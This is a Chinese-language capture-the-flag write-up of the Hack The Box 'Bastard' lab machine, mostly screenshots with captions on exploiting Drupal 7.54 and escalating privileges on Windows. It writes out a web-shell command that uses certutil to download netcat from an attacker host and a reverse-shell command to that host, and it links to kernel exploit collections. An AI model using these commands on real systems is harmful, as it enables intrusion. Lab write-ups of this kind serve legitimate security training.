---
title: "HTB · Bastard"
published: 2024-10-11T14:45:00.000+00:00
description: "版本是7.54： 判断一下，基本能用的就这些： 第一个遇到需要寻找一个端点，来进行渗透测试： 通过gobuster发现node： 对该目录接着进行扫描，发现01： 访问一下： 点击： 把rest和rest endpoint输入进去： 执行成"
category: "HTB"
tags: ["Windows"]
draft: false
lang: zh_CN
---
## 端口扫描：

![](./img-01.webp)

![](./img-02.webp)

### 获取立足点

![](./img-03.webp)

![](./img-04.webp)

版本是7.54：

![](./img-05.webp)

判断一下，基本能用的就这些：

![](./img-06.webp)

第一个遇到需要寻找一个端点，来进行渗透测试：

![](./img-07.webp)

通过gobuster发现node：

![](./img-08.webp)

对该目录接着进行扫描，发现01：

![](./img-09.webp)

访问一下：

![](./img-10.webp)

点击：

![](./img-11.webp)

把rest和rest_endpoint输入进去：

![](./img-12.webp)

执行成功：

![](./img-13.webp)

替换代码：

![](./img-14.webp)

执行：

![](./img-15.webp)

上传nc:

http://10.10.10.9/cxk.php?cxk=certutil -urlcache -split -f http://10.10.16.4/nc64.exe C:\Windows\Temp\b.exe

![](./img-16.webp)

反弹shell:

start C:\Windows\Temp\b.exe -e cmd.exe 10.10.16.4 9999 

![](./img-17.webp)

用第二个rb的脚本也是可以的：

![](./img-18.webp)

![](./img-19.webp)

## 提权

![](./img-20.webp)

ipconfig:

![](./img-21.webp)

user.txt:

![](./img-22.webp)

运行我们的脚本：

[https://github.com/carlospolop/PEASS-ng/releases/tag/20231224-836b4ac9](https://github.com/carlospolop/PEASS-ng/releases/tag/20231224-836b4ac9)

winpeass

![](./img-23.webp)

其实也得看一下这些里面哪些是常用的，和有EXP的：

[https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)

[https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS15-051](https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS15-051)

这里选一个，用得比较多的：

https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md#tools

![](./img-24.webp)

：

![](./img-25.webp)

![](./img-26.webp)

![](./img-27.webp)